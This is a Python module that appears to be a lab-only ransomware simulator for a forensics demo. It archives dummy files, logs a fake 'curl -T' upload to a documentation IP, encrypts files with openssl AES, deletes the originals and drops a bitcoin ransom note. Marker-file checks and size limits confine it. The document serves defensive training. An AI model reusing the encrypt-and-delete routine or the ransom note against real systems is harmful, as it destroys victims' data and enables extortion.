"""LAB ONLY. A harmless ransomware simulator for demo scenario 2 (owner request 2026-12-14). Never part of the product.

It plays the attacker's steps on made-up evidence inside the lab VM:
  1. "exfiltration": packs every dummy file of the target folder into an archive in the staging folder and appends
     one log line saying the archive was uploaded (no connection is ever made; the address is a documentation
     address, 203.0.113.50 from TEST-NET-3);
  2. encrypts each file with AES-256-CBC through `openssl enc -pbkdf2 -salt` (Python's standard library has no AES),
     writes it as NAME.locked and deletes the original;
  3. drops a ransom note (README_RESTORE.txt) in every folder it touched;
  4. deletes the archive (unless delete_archive=False), as the story says.
Safety (all tested in tests/test_ransom_sim.py):
  * it acts only inside folders that hold the marker file MARKER with exactly MARKER_TEXT (made by mark());
    the target, the staging folder and the log file must all be inside marked folders;
  * no symbolic links, at most MAX_FILES files and MAX_FILE bytes each, or it refuses before changing anything;
  * openssl runs with an argument list (no shell) and the passphrase goes through an environment variable;
  * the passphrase is returned for the ground truth, so every file can be decrypted with decrypt().
It does not spread, persist, scan, connect or touch anything outside the marked folders.
"""
from __future__ import annotations

import hashlib
import os
import shutil
import subprocess
import zipfile
from datetime import datetime, timezone
from pathlib import Path

MARKER = "FORENSICSRE-LAB-TARGET"
MARKER_TEXT = "ForensicsRE lab target: dummy files only. The lab ransomware simulator may act here.\n"
MAX_FILES = 500
MAX_FILE = 16 * 1024 * 1024
NOTE_NAME = "README_RESTORE.txt"
NOTE_TEXT = ("ATTENTION!\nAll your documents are encrypted and a copy of them is on our server.\n"
             "To decrypt them and keep the copy private, pay 0.05 bitcoin to the wallet in the portal.\n"
             "Open the portal with Tor Browser (.onion address in the chat). Do not rename the .locked files.\n"
             "(ForensicsRE lab demo: this note is made up; nobody will answer.)\n")
CIPHER = "AES-256-CBC (openssl enc -pbkdf2 -salt)"
UPLOAD_TO = "http://203.0.113.50/upload"


def mark(folder) -> None:
    folder = Path(folder)
    folder.mkdir(parents=True, exist_ok=True)
    (folder / MARKER).write_text(MARKER_TEXT, encoding="utf-8")


def _marked(folder: Path) -> bool:
    m = folder / MARKER
    return m.is_file() and not m.is_symlink() and m.read_text(encoding="utf-8", errors="replace") == MARKER_TEXT


def _inside_marked(path: Path) -> bool:
    path = path.resolve()
    return any(_marked(p) for p in [path, *path.parents] if p.is_dir())


def _sha(path: Path) -> str:
    return hashlib.sha256(path.read_bytes()).hexdigest()


def _openssl(openssl):
    exe = openssl or shutil.which("openssl")
    if not exe:
        raise RuntimeError("openssl is not installed; the simulator needs it for AES (the standard library has none)")
    return exe


def _enc(exe, src: Path, dst: Path, passphrase: str, decrypt=False):
    env = dict(os.environ, FRE_SIM_PASS=passphrase)
    cmd = [exe, "enc", "-aes-256-cbc", "-pbkdf2", "-salt", "-in", str(src), "-out", str(dst), "-pass", "env:FRE_SIM_PASS"]
    if decrypt:
        cmd.insert(2, "-d")
    p = subprocess.run(cmd, capture_output=True, env=env)
    if p.returncode:
        raise RuntimeError(f"openssl failed on {src.name}: {p.stderr.decode(errors='replace')[-200:]}")


def decrypt(locked, passphrase: str, openssl=None) -> bytes:
    locked = Path(locked)
    out = locked.with_name(locked.name + ".decrypted-check")
    _enc(_openssl(openssl), locked, out, passphrase, decrypt=True)
    try:
        return out.read_bytes()
    finally:
        out.unlink()


def simulate(target, exfil_dir, log_path, passphrase: str, *, ext=".locked", delete_archive=True,
             max_files=MAX_FILES, max_file=MAX_FILE, openssl=None, archive_name="x.zip") -> dict:
    target, exfil_dir, log_path = Path(target).resolve(), Path(exfil_dir).resolve(), Path(log_path)
    if not _marked(target):
        raise ValueError(f"{target} has no lab marker file ({MARKER} with the marker text); refusing")
    if not _marked(exfil_dir):
        raise ValueError(f"{exfil_dir} has no lab marker file; refusing")
    if not _inside_marked(log_path.parent if log_path.parent.exists() else log_path.parent.parent):
        raise ValueError(f"the log file {log_path} is not inside a marked lab folder; refusing")
    files = []
    for p in sorted(target.rglob("*")):
        if p.is_symlink():
            raise ValueError(f"symbolic link {p} in the target; refusing")
        if p.is_file() and p.name not in (MARKER, NOTE_NAME) and p.resolve() != log_path.resolve():
            files.append(p)
    if len(files) > max_files:
        raise ValueError(f"{len(files)} files is more than the limit of {max_files}; refusing")
    big = [p for p in files if p.stat().st_size > max_file]
    if big:
        raise ValueError(f"{big[0]} is larger than {max_file} bytes; refusing")
    exe = _openssl(openssl)
    rel = lambda p: p.relative_to(target).as_posix()  # noqa: E731
    # 1. exfiltration: archive and one log line
    archive = exfil_dir / archive_name
    with zipfile.ZipFile(archive, "x", zipfile.ZIP_DEFLATED) as z:
        for p in files:
            z.write(p, rel(p))
    with open(archive, "r+b") as fh:         # the "upload" reads the whole archive; make sure it is on the disk
        os.fsync(fh.fileno())
    arch = {"name": archive_name, "sha256": _sha(archive), "size": archive.stat().st_size, "deleted": False}
    log_path.parent.mkdir(parents=True, exist_ok=True)
    when = datetime.now(timezone.utc).strftime("%Y-%m-%dT%H:%M:%SZ")
    line = (f"{when} transfer: upload {archive_name} ({arch['size']} bytes) to {UPLOAD_TO} with curl -T, "
            f"status 200")
    with open(log_path, "a", encoding="utf-8", newline="\n") as fh:
        fh.write(line + "\n")
    # 2. encrypt, rename, delete the original
    enc = []
    for p in files:
        locked = p.with_name(p.name + ext)
        original_sha = _sha(p)
        _enc(exe, p, locked, passphrase)
        enc.append({"original": rel(p), "original_sha256": original_sha, "size": p.stat().st_size,
                    "locked": rel(locked), "locked_sha256": _sha(locked), "locked_size": locked.stat().st_size})
        p.unlink()
    # 3. ransom notes
    notes = []
    for folder in sorted({p.parent for p in files}):
        (folder / NOTE_NAME).write_text(NOTE_TEXT, encoding="utf-8", newline="\n")
        notes.append(rel(folder / NOTE_NAME))
    # 4. delete the archive
    if delete_archive:
        archive.unlink()
        arch["deleted"] = True
    return {"archive": arch, "log_line": line, "log_file": str(log_path), "encrypted": enc, "notes": notes,
            "note_sha256": hashlib.sha256(NOTE_TEXT.encode()).hexdigest(), "cipher": CIPHER,
            "passphrase": passphrase}
